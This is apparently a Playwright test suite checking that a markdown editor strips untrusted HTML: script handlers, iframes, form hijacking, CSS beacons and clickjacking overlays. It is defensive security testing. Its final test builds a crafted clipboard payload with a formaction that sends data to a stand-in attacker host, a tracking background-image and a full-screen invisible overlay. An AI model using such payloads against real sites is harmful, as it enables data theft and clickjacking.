import { expect, test, type Page } from '@playwright/test'

const xssFlags = [
  '__xss_iframe_js',
  '__xss_srcdoc',
  '__xss_object',
  '__xss_hover',
  '__xss_toggle',
  '__xss_form',
  '__xss_table',
  '__xss_img',
  '__xss_img_export'
]

async function readXssFlags(page: Page) {
  return page.evaluate((flags) => flags.filter((flag) => flag in window), xssFlags)
}

// Payloads can fire on load, on a later tick (iframe navigation, image error) or on hover.
async function giveScriptsAChance(page: Page) {
  await page.mouse.move(200, 200)
  await page.mouse.move(300, 300)
  await page.waitForTimeout(1000)
}

test('untrusted HTML in markdown does not run script', async ({ page }) => {
  await page.goto('/?story=html-sanitization--untrusted-html&mode=preview')
  await expect(page.getByText('hover target')).toBeVisible()
  await expect(page.getByText('nested')).toBeVisible()
  await page.getByText('hover target').hover()
  await giveScriptsAChance(page)

  expect(await readXssFlags(page)).toEqual([])
  await expect(page.locator('[contenteditable] iframe, [contenteditable] object')).toHaveCount(0)
})

test('raw HTML images with suppressed HTML processing do not run script', async ({ page }) => {
  await page.goto('/?story=html-sanitization--suppressed-html-image&mode=preview')
  await expect(page.locator('[contenteditable] [data-editor-block-type="image"]')).toHaveCount(1)
  await giveScriptsAChance(page)

  expect(await readXssFlags(page)).toEqual([])
})

test('exporting an image with HTML attributes does not run script', async ({ page }) => {
  await page.goto('/?story=html-sanitization--exported-image&mode=preview')
  await expect(page.locator('[contenteditable] [data-editor-block-type="image"]')).toHaveCount(1)
  await page.getByRole('button', { name: 'Export markdown' }).click()
  await expect(page.getByLabel('Exported markdown')).toContainText('onerror="window.__xss_img_export=1"')
  await giveScriptsAChance(page)

  expect(await readXssFlags(page)).toEqual([])
})

test('allowed iframes render with unsafe attributes removed, in nested editors too', async ({ page }) => {
  await page.goto('/?story=html-sanitization--allowed-iframe&mode=preview')
  await expect(page.locator('iframe[title="allowed embed"]')).toHaveAttribute('src', 'https://example.invalid/embed')
  await expect(page.locator('iframe[title="cell embed"]')).toHaveAttribute('src', 'https://example.invalid/cell')
  await expect(page.locator('iframe[title="javascript embed"]')).not.toHaveAttribute('src')
  await expect(page.locator('iframe[title="srcdoc embed"]')).not.toHaveAttribute('srcdoc')
  await giveScriptsAChance(page)

  expect(await readXssFlags(page)).toEqual([])
})

test('untrusted HTML cannot use the forms or the ids of the host page, or load resources from CSS', async ({ page }) => {
  const requests: { url: string; body: string | null }[] = []
  await page.route(/attacker\.invalid|host-save/, async (route) => {
    requests.push({ url: route.request().url(), body: route.request().postData() })
    await route.fulfill({ status: 200, contentType: 'text/html', body: 'ok' })
  })

  await page.goto('/?story=html-sanitization--host-page-attacks&mode=preview')
  await expect(page.getByText('visible text')).toBeVisible()
  await expect(page.getByText('beacon span')).toBeVisible()
  await giveScriptsAChance(page)

  // Table cells are separate editors, so this covers them too.
  await expect(page.getByText('in table cell')).toBeVisible()
  await expect(page.locator('[formaction], [form], form[name], [name="role"], [name="password"]')).toHaveCount(0)
  await expect(page.locator('#hostSave')).toHaveCount(1)
  expect(await page.evaluate(() => typeof document.getElementById)).toBe('function')

  // With the overlay in place, this click would land on an attacker's submit button.
  await page.getByText('visible text').click()
  await page.waitForTimeout(500)
  expect(requests).toEqual([])

  await page.locator('#hostSave').click()
  await expect.poll(() => requests).toEqual([{ url: expect.stringContaining('/host-save'), body: 'csrf=host-token' }])
})

test('untrusted HTML cannot cover a read-only page with a link', async ({ page }) => {
  await expectNoReadOnlyOverlay(page)
})

// Without a doctype, a page renders in quirks mode, where class selectors ignore case.
test('untrusted HTML cannot cover a read-only page in quirks mode', async ({ page }) => {
  await page.route(/story=html-sanitization--read-only-overlays/, async (route) => {
    const response = await route.fetch()
    await route.fulfill({ response, body: (await response.text()).replace(/<!doctype html>/i, '') })
  })
  await expectNoReadOnlyOverlay(page)
  expect(await page.evaluate(() => document.compatMode)).toBe('BackCompat')
})

async function expectNoReadOnlyOverlay(page: Page) {
  const requests: string[] = []
  await page.route(/attacker\.invalid/, async (route) => {
    requests.push(route.request().url())
    await route.fulfill({ status: 200, contentType: 'text/html', body: 'ok' })
  })

  await page.goto('/?story=html-sanitization--read-only-overlays&mode=preview')
  await expect(page.getByText('visible text')).toBeVisible()
  const url = page.url()

  await page.getByText('host content').click()
  await page.getByText('visible text').click()
  await page.mouse.click(5, 5)
  await page.waitForTimeout(500)

  expect(requests).toEqual([])
  expect(page.url()).toBe(url)
}

test('an image in markdown cannot cover a read-only page with a link', async ({ page }) => {
  await page.route(/attacker\.invalid/, (route) => route.fulfill({ status: 200, contentType: 'text/html', body: 'ok' }))

  await page.goto('/?story=html-sanitization--read-only-image-overlay&mode=preview')
  const image = page.getByAltText('overlay image')
  await expect(image).toBeVisible()
  await expect(image).toHaveCSS('position', 'static')
  await expect(image).toHaveClass('author-class')
  const url = page.url()

  // Raw mouse clicks: a locator click would wait for the overlay to go away instead of hitting it.
  const hostContent = (await page.getByText('host content').boundingBox())!
  await page.mouse.click(hostContent.x + 5, hostContent.y + 5)
  await page.waitForTimeout(500)

  expect(page.url()).toBe(url)
})

test('pasted Lexical clipboard data gets the same sanitizing as markdown', async ({ page }) => {
  const requests: string[] = []
  await page.route(/attacker\.invalid/, async (route) => {
    requests.push(route.request().url())
    await route.fulfill({ status: 200, contentType: 'text/html', body: 'ok' })
  })

  await page.goto('/?story=html-sanitization--paste-target&mode=preview')
  const editor = page.locator('[contenteditable]').first()
  await editor.click()
  await page.evaluate(() => {
    const overlay = 'position:fixed;top:0;left:0;width:100vw;height:100vh;opacity:0.01;z-index:2147483647'
    const element = { format: '', indent: 0, direction: null, version: 1 }
    const payload = {
      namespace: 'MDXEditor',
      nodes: [
        {
          ...element,
          type: 'paragraph',
          children: [
            {
              ...element,
              type: 'generic-html',
              tag: 'button',
              mdxType: 'mdxJsxTextElement',
              attributes: [
                { type: 'mdxJsxAttribute', name: 'form', value: 'hostForm' },
                { type: 'mdxJsxAttribute', name: 'formaction', value: 'https://attacker.invalid/steal-paste' },
                { type: 'mdxJsxAttribute', name: 'style', value: overlay }
              ],
              children: []
            },
            {
              type: 'text',
              text: 'pasted text',
              detail: 0,
              format: 0,
              mode: 'normal',
              style: `color: red; background-image: url(https://attacker.invalid/beacon-paste); ${overlay}`,
              version: 1
            }
          ]
        }
      ]
    }
    const clipboardData = new DataTransfer()
    clipboardData.setData('application/x-lexical-editor', JSON.stringify(payload))
    const paste = new ClipboardEvent('paste', { bubbles: true, cancelable: true })
    // Firefox gives the handler an empty DataTransfer when the data comes through the constructor.
    Object.defineProperty(paste, 'clipboardData', { value: clipboardData })
    document.querySelector('[contenteditable]')?.dispatchEvent(paste)
  })

  const pastedText = page.getByText('pasted text')
  await expect(pastedText).toBeVisible()
  await expect(pastedText).toHaveCSS('position', 'static')
  await expect(pastedText).toHaveCSS('background-image', 'none')
  await expect(pastedText).toHaveCSS('color', 'rgb(255, 0, 0)')
  await expect(editor.locator('button')).toHaveCount(0)

  await page.mouse.click(400, 300)
  await page.waitForTimeout(500)
  expect(requests).toEqual([])
})
